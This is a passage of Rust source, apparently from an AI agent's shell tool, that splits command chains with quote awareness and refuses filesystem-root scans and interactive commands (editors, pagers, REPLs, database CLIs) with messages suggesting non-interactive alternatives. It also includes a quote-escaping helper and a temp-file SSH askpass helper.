    let starts_with_digit = tok.chars().next().is_some_and(|c| c.is_ascii_digit());
    starts_with_digit && tok.contains(['>', '<'])
}

/// A word that stands in front of the command that actually runs.
fn is_wrapper(tok: &str) -> bool {
    matches!(
        basename(tok),
        "sudo" | "time" | "nice" | "env" | "nohup" | "command" | "builtin" | "exec"
    )
}

/// Refusal text for an unbounded scan of the filesystem root (#915 arm 2).
const ROOT_SCAN_REFUSAL: &str = concat!(
    "unbounded scan of the filesystem root — `environment.md` forbids it: a `find /` / ",
    "`du /` stampedes the disk for minutes and starves every other lane's ledger write. ",
    "Name the subtree instead, e.g. `find /root/<project> -name <pattern>`"
);

/// Is this (already lowercased) simple command an unbounded scan of `/`
/// (#915 arm 2)?
///
/// Six lanes ran one in a single poll window, each between two and twenty
/// minutes of wall clock, and the path was readable from a skill file the whole
/// time. `environment.md` codified the prohibition; nothing enforced it at the
/// tool.
///
/// The operand position is what separates a scan from a search: for `grep` the
/// FIRST non-flag token is the pattern and only the tokens after it are paths,
/// so a bare `grep -r PATTERN` — which reads stdin, not `/` — cannot match.
fn unbounded_root_scan(chain: &str) -> Option<&'static str> {
    /// Is `tok` one of the root spellings this rule refuses?
    fn is_root(tok: &str) -> bool {
        matches!(
            tok.trim_matches(|c| c == '"' || c == '\''),
            "/" | "/*" | "//"
        )
    }

    /// Does a `grep`-family flag cluster ask for recursion?
    fn recursive_flag(tok: &str) -> bool {
        if tok == "--recursive" || tok == "--dereference-recursive" {
            return true;
        }
        // Short cluster (`-rn`, `-rE`, `-rf`); long flags like `--include=…` are
        // not clusters and must not be read as one.
        tok.starts_with('-') && !tok.starts_with("--") && tok[1..].contains(['r', 'R'])
    }

    let tokens: Vec<&str> = chain.split_whitespace().collect();
    // The command word, past a prefix that wraps another command.
    let mut idx = 0;
    while idx < tokens.len()
        && matches!(
            tokens[idx],
            "sudo" | "time" | "nice" | "env" | "nohup" | "command" | "builtin"
        )
    {
        idx += 1;
    }
    // `VAR=value` assignments may precede the command word.
    while idx < tokens.len() && tokens[idx].contains('=') && !tokens[idx].starts_with('-') {
        idx += 1;
    }
    let word = tokens.get(idx)?.rsplit('/').next().unwrap_or("");
    let rest = &tokens[idx + 1..];

    match word {
        // `find`/`du` take their paths first; a bare `/` anywhere in the
        // operands is the whole filesystem.
        "find" | "du" => rest
            .iter()
            .copied()
            .any(is_root)
            .then_some(ROOT_SCAN_REFUSAL),
        // `grep -r`: operands[0] is the pattern, everything after it is a path.
        "grep" | "egrep" | "fgrep" => {
            if !rest.iter().copied().any(recursive_flag) {
                return None;
            }
            rest.iter()
                .copied()
                .filter(|t| !t.starts_with('-'))
                .skip(1)
                .any(is_root)
                .then_some(ROOT_SCAN_REFUSAL)
        }
        _ => None,
    }
}

/// Split a shell command string into executable segments (`a && b`, `a; b`, `a | b`,
/// multi-line commands), respecting POSIX single quotes (`'...'`), double quotes (`"..."`),
/// and backslash escapes (`\`).
///
/// Within quotes or behind backslashes, `;`, `|`, `&`, and newlines do not delimit segments.
/// This prevents false-positive interactive rejections when patterns or messages contain
/// pipeline or alternation characters, e.g.:
/// `git log --grep="feat: add | fix: remove"` or `echo "git push|git commit"`.
pub(crate) fn split_command_segments(command: &str) -> Vec<String> {
    let mut segments = Vec::new();
    let mut cur = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    for ch in command.chars() {
        if escaped {
            cur.push(ch);
            escaped = false;
            continue;
        }

        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            cur.push(ch);
            continue;
        }

        if in_double {
            if ch == '\\' {
                escaped = true;
                cur.push(ch);
            } else if ch == '"' {
                in_double = false;
                cur.push(ch);
            } else {
                cur.push(ch);
            }
            continue;
        }

        match ch {
            '\\' => {
                escaped = true;
                cur.push(ch);
            }
            '\'' => {
                in_single = true;
                cur.push(ch);
            }
            '"' => {
                in_double = true;
                cur.push(ch);
            }
            ';' | '|' | '&' | '\n' => {
                let trimmed = cur.trim();
                if !trimmed.is_empty() {
                    segments.push(trimmed.to_string());
                }
                cur.clear();
            }
            _ => {
                cur.push(ch);
            }
        }
    }

    let trimmed = cur.trim();
    if !trimmed.is_empty() {
        segments.push(trimmed.to_string());
    }

    segments
}

/// Strip any single- or double-quotes from `s`.
/// Used when checking command prefix matches so that e.g. `"git" add -p` or
/// `'git'` commit is still matched.
fn strip_quotes(s: &str) -> String {
    s.chars().filter(|&c| c != '\'' && c != '"').collect()
}

/// fail *silently*: stdin=/dev/null returns EOF, the program exits with
/// code 0, output looks plausible, and the agent retries the same
/// command thinking it just needs another shot. Cut the loop on attempt
/// 1 with a clear message that names the alternative.
pub(crate) fn check_interactive_command(command: &str) -> Option<&'static str> {
    // Walk each segment of a chain (`a && b`, `a; b`, `a || b`) and
    // check the first token of each — protects against e.g. `cd foo && vim bar`.
    // We use quote-aware segmentation so `;`, `|`, `&` inside quotes or escaped
    // do not split segments (#205).
    let raw_segments = split_command_segments(command);

    for raw_seg in raw_segments {
        let normalized: String = raw_seg
            .split_whitespace()
            .collect::<Vec<&str>>()
            .join(" ")
            .to_lowercase();

        let seg = normalized.as_str();

        // Skip leading env-var assignments (e.g. `EDITOR=vim git commit`)
        let cmd_start = seg
            .split_whitespace()
            .find(|tok| !tok.contains('='))
            .unwrap_or(seg);
        let cmd_seg = &seg[seg.find(cmd_start).unwrap_or(0)..];

        // Strip quotes for command token checks
        let unquoted_seg = strip_quotes(cmd_seg);

        // `git add -p` / `--patch` / `-i` / `--interactive`
        if unquoted_seg.starts_with("git add ")
            && (unquoted_seg.contains(" -p")
                || unquoted_seg.contains(" --patch")
                || unquoted_seg.contains(" -i")
                || unquoted_seg.contains(" --interactive"))
        {
            return Some(
                "`git add -p` / `git add -i` is interactive and won't work — stdin is /dev/null so it exits silently after printing the first hunk. \
                 Stage specific files with `git add <path>` (or `git add -A` for everything), or apply a precomputed patch with `git apply <patch>`. \
                 If you really need hunk-level granularity, use `git diff > /tmp/x.patch`, edit it, then `git apply --cached /tmp/x.patch`.",
            );
        }

        // `git rebase -i` / `--interactive`
        if unquoted_seg.starts_with("git rebase ")
            && (unquoted_seg.contains(" -i") || unquoted_seg.contains(" --interactive"))
        {
            return Some(
                "`git rebase -i` is interactive and won't work — stdin is /dev/null. \
                 For squashing use `git reset --soft <base>` then `git commit -m`; \
                 for non-interactive autosquash run `GIT_SEQUENCE_EDITOR=: git rebase -i --autosquash <base>`.",
            );
        }

        // `git commit` with no message source — opens an editor.
        // Short-flag combos like `-am` / `-ma` count as a message
        // source; long form `--message=...` too.
        if unquoted_seg.starts_with("git commit")
            && !unquoted_seg.contains(" -m")
            && !unquoted_seg.contains(" -am")
            && !unquoted_seg.contains(" -ma")
            && !unquoted_seg.contains(" --message")
            && !unquoted_seg.contains(" -f ")
            && !unquoted_seg.contains(" --file")
            && !unquoted_seg.contains(" --no-edit")
            && !unquoted_seg.contains(" -c ")
            && !unquoted_seg.contains(" --reuse-message")
            && !unquoted_seg.contains(" -c=")
            && !unquoted_seg.contains(" --fixup")
            && !unquoted_seg.contains(" --squash")
        {
            return Some(
                "`git commit` without a message opens an editor (interactive) — stdin is /dev/null. \
                 Pass `-m \"...\"` directly, or use `--no-edit` when amending.",
            );
        }

        // Standalone editors / pagers / TUI viewers — reject when they're
        // the actual command (not in the middle of a longer pipeline).
        let first_word = unquoted_seg.split_whitespace().next().unwrap_or("");
        // Every arm below reads its arguments from the SAME quote-aware view
        // that produced `first_word`, so one segment is never interpreted two
        // different ways inside a single predicate (#555).
        let args: Vec<&str> = unquoted_seg.split_whitespace().skip(1).collect();

        // Editors have no useful non-interactive output mode. Measured with
        // this tool's stdin/stdout: `vim FILE` and `nano FILE` both fail with
        // escape-sequence noise, and bare `vim`/`ed` exit having done nothing.
        // Only the informational queries produce output, so that is the one
        // shape worth letting through. (Contrast the pagers just below, where
        // a file operand genuinely works.)
        if matches!(
            first_word,
            "vim" | "vi" | "nvim" | "nano" | "emacs" | "pico" | "ed" | "joe" | "micro"
        ) && !has_editor_info_flag(&args)
        {
            return Some(
                "Editors (vim/nvim/nano/emacs/...) need a TTY and cannot run here — \
                 use the `edit_file` or `write_file` tool to modify a file. Informational \
                 queries such as `vim --version` or `nano -h` are allowed.",
            );
        }

        // Pagers with no operand read stdin, which is /dev/null. Measured:
        // bare `less`, `less -R` and `more` all return rc=0 with zero bytes of
        // output — the silent no-op this guard exists to break. With an operand
        // they work (`less FILE` prints the file, `man man` prints 36948 bytes),
        // and `man -w TOPIC` / `less --version` are informational queries that
        // also produce output, so both shapes are allowed.
        if matches!(first_word, "less" | "more" | "most" | "man")
            && !has_operand(&args)
            && !has_info_flag(&args)
        {
            return Some(
                "Pagers with nothing to page (less/more/man) read /dev/null stdin and produce \
                 nothing. Give them a file or topic (`less FILE`, `man TOPIC`), or use `cat`, \
                 `head`, `tail` — e.g. `git log | cat`.",
            );
        }

        // TUI process viewers: measured, bare `top` and bare `htop` fail
        // immediately without a TTY, while `top -b -n 1` and `htop --version`
        // both work. Only the argument-less form is the trap.
        if matches!(first_word, "top" | "htop" | "btop" | "atop" | "iotop") && is_bare(&args) {
            return Some(
                "Interactive process viewers (top/htop/...) need a TTY. Use `top -b -n 1`, \
                 `ps aux` or `ps -ef` for a snapshot, or `ps aux --sort=-%cpu | head`.",
            );
        }
        // REPLs without a script argument, or invoked in explicit interactive
        // mode (#555). The predicate tests the property that matters —
        // interactivity — rather than a flag allowlist: with this tool's stdin
        // detached to /dev/null, a bare invocation and an explicit `-i` both
        // read EOF, exit 0 having done nothing, and stall the loop on a retry.
        // Informational and one-shot flags (`--version`, `--help`, `-p`,
        // `--check`, `-c`, `-e`, `-m`) are genuinely non-interactive: they
        // produce output and terminate, so they pass.
        if matches!(
            first_word,
            "python" | "python3" | "node" | "irb" | "ghci" | "scala"
        ) {
            // `args` is the same quote-aware view that produced `first_word`,
            // hoisted above, so this arm does not re-parse the segment.
            let bare = is_bare(&args);
            let interactive = args.iter().any(|t| *t == "-i" || *t == "--interactive");
            if bare || interactive {
                return Some(
                    "Bare REPLs (python/node/irb/ghci) read /dev/null stdin, exit 0 \
                     having done nothing, and stall the loop. Run a programme instead: \
                     `python3 -c \"...\"` / `node -e \"...\"`, or save to a file and run it.",
                );
            }
        }
        // Database / Redis CLIs without a query. The old tests were substring
        // matches on " -c " / " -e ", so they rejected the joined and long
        // forms (`psql -c"SELECT 1"`, `mysql --execute=...`) even though those
        // are exactly as non-interactive as the spaced ones. Test the property
        // instead: does the invocation supply a command or a script?
        if first_word == "psql"
            && !has_sql_source(&args, "-c", "--command")
            && !has_sql_source(&args, "-f", "--file")
        {
            return Some(
                "`psql` with no command or script opens a REPL — pass `-c \"SQL\"`, \
                 `--command=\"SQL\"`, `-f script.sql` or `--file=script.sql`.",
            );
        }
        if first_word == "mysql" && !has_sql_source(&args, "-e", "--execute") {
            return Some(
                "`mysql` with no statement opens a REPL — pass `-e \"SQL\"` or `--execute=\"SQL\"`.",
            );
        }
        // `redis-cli` opens a REPL whenever no subcommand is given, INCLUDING
        // when connection flags are present (`redis-cli -h HOST`). The old test
        // compared the word count to 1, so it let that case straight through —
        // the arm's own failure mode — while refusing nothing else.
        if first_word == "redis-cli" && !redis_cli_has_command(&args) {
            return Some(
                "`redis-cli` with no subcommand opens a REPL — pass the command directly, \
                 e.g. `redis-cli -h HOST GET key`.",
            );
        }

        // Interactive selectors / TUIs commonly invoked by mistake. Measured:
        // bare `tmux` and bare `screen` both fail immediately, while `tmux -V`,
        // `tmux ls` and `screen -ls` either work or fail with a real diagnostic
        // the agent can act on — so only the argument-less form is refused.
        if matches!(first_word, "fzf" | "gum" | "tmux" | "screen") && is_bare(&args) {
            return Some(
                "Interactive TUI tools (fzf/gum/tmux/screen) need a TTY and cannot be driven \
                 from this tool. Non-interactive forms (`tmux -V`, `screen -ls`) are allowed.",
            );
        }
    }

    None
}

/// True when the invocation carries no argument after the command word.
///
/// This is the shape that silently does nothing here: with stdin detached to
/// /dev/null the command reads EOF, exits 0 and produces no output, so the
/// agent sees "success" and retries the same command. Measured for bare
/// `less`, `more`, `node`, `python3`, `ed`, `screen` and `htop` (#555).
fn is_bare(args: &[&str]) -> bool {
    args.is_empty()
}

/// True when the invocation is an informational query (`--version`,
/// `--help`). This is the one shape that reliably produces output with no TTY
/// and no operand, so it is the escape hatch the pager and editor arms need.
/// Measured: `less --version` → 285 bytes, `less --help` → 13067,
/// `more --help` → 899, `man --help` → 3261.
///
/// The SHORT `-h` is deliberately NOT accepted here, even though it is help for
/// several of these binaries: `less -h` measured rc=0 with ZERO bytes of output.
/// Accepting it would let a silent no-op through — the exact defect this guard
/// exists to catch — and would be a regression, since the pre-#555 arm refused
/// it. Families whose short form IS safely informational opt in through
/// `has_editor_info_flag`.
fn has_info_flag(args: &[&str]) -> bool {
    args.iter().any(|t| matches!(*t, "--version" | "--help"))
}

/// Editors additionally accept `-h`: measured, `vim -h` → 2369 bytes,
/// `nano -h` → 4365, `ed -h` → 2022, `pico -h` → 4365, all printing usage.
/// The pager family cannot share this, because `less -h` prints nothing at all.
fn has_editor_info_flag(args: &[&str]) -> bool {
    has_info_flag(args) || args.contains(&"-h")
}

/// True when any argument is a non-flag operand — a file path, a manual topic.
/// Distinguishes an invocation that acts on something from one that waits on
/// stdin (which is /dev/null here).
fn has_operand(args: &[&str]) -> bool {
    args.iter().any(|t| !t.starts_with('-'))
}

/// True when `args` supply a command or script through any spelling the client
/// accepts for the flag pair `short`/`long`: `-c SQL`, `-cSQL`,
/// `--command SQL`, `--command=SQL`. The previous `contains(" -c ")` matched
/// only the first of those, so it refused genuinely non-interactive forms
/// (#555).
fn has_sql_source(args: &[&str], short: &str, long: &str) -> bool {
    let long_eq = format!("{}=", long);
    args.iter().any(|t| {
        *t == short
            || *t == long
            || t.starts_with(long_eq.as_str())
            || (t.starts_with(short) && t.len() > short.len())
    })
}

/// redis-cli flags whose value is the NEXT argument, so that value is not
/// mistaken for a subcommand.
fn redis_cli_flag_takes_value(tok: &str) -> bool {
    matches!(
        tok,
        "-h" | "-p"
            | "-a"
            | "-u"
            | "-s"
            | "-n"
            | "--host"
            | "--port"
            | "--pass"
            | "--user"
            | "--dbnum"
            | "--sock"
    )
}

/// True when `args` contain a redis subcommand rather than only connection
/// flags. `redis-cli` opens a REPL with no subcommand, including
/// `redis-cli -h HOST` — the case the old word-count test let straight through.
///
/// Implemented from the documented CLI contract: redis-cli is not installed on
/// this host, so unlike every other arm here this one is NOT measured (#555).
fn redis_cli_has_command(args: &[&str]) -> bool {
    let mut i = 0;
    while i < args.len() {
        let tok = args[i];
        if !tok.starts_with('-') {
            // A bare word is the subcommand: `GET key`, `PING`.
            return true;
        }
        // `--host=HOST` assigns inline; `-h HOST` takes the next argument.
        let head = tok.split('=').next().unwrap_or(tok);
        if redis_cli_flag_takes_value(head) {
            i += if tok.contains('=') { 1 } else { 2 };
        } else if tok.starts_with("--") && !tok.contains('=') {
            // A long option with neither a known arity nor an inline value is
            // command-like and runs to completion — `--scan`, `--version`,
            // `--help`. Treating these as subcommands avoids the false
            // positives that would otherwise reintroduce #555 in this arm.
            return true;
        } else {
            i += 1;
        }
    }
    false
}

/// Wrap `s` in POSIX single quotes so it survives /bin/sh expansion verbatim.
/// `'` inside the input becomes `'\''` (close, escaped quote, reopen).
pub(crate) fn posix_single_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for ch in s.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

/// Tempfile-backed `SSH_ASKPASS` script.
///
/// SSH consults `$SSH_ASKPASS` (with `SSH_ASKPASS_REQUIRE=force`) when it
/// can't open a TTY. The script we point at must be executable and emit
/// the password on stdout. We materialise both files in the process tempdir,
/// chmod 0700, and clean up on `Drop` so the secret never lingers.
struct SshAskpass {
    _password_file: tempfile::NamedTempFile,
    script_file: tempfile::NamedTempFile,
}

impl SshAskpass {
    fn new(password: &str) -> std::io::Result<Self> {
        use std::io::Write;

        // 1. Password file (mode 0600, owner-only).
        let mut pw_file = tempfile::Builder::new()
            .prefix("opencrabs-ssh-pw-")
            .tempfile()?;
        pw_file.write_all(password.as_bytes())?;
        pw_file.flush()?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let perms = std::fs::Permissions::from_mode(0o600);
            std::fs::set_permissions(pw_file.path(), perms)?;
        }

        // 2. Askpass script (mode 0700, owner-only executable).
        // `cat` is universally available; the script just dumps the
        // password file. The path goes through POSIX single-quote escaping
        // so $TMPDIR containing quotes/$/backticks can't break out.
        let pw_path = pw_file.path().to_string_lossy().to_string();
        let script_body = format!("#!/bin/sh\nexec cat {}\n", posix_single_quote(&pw_path));
        let mut script_file = tempfile::Builder::new()
            .prefix("opencrabs-ssh-askpass-")
            .suffix(".sh")
            .tempfile()?;
        script_file.write_all(script_body.as_bytes())?;
        script_file.flush()?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let perms = std::fs::Permissions::from_mode(0o700);
            std::fs::set_permissions(script_file.path(), perms)?;
        }

        Ok(Self {
            _password_file: pw_file,
            script_file,
        })
    }

    fn script_path(&self) -> &std::path::Path {
        self.script_file.path()
    }
}
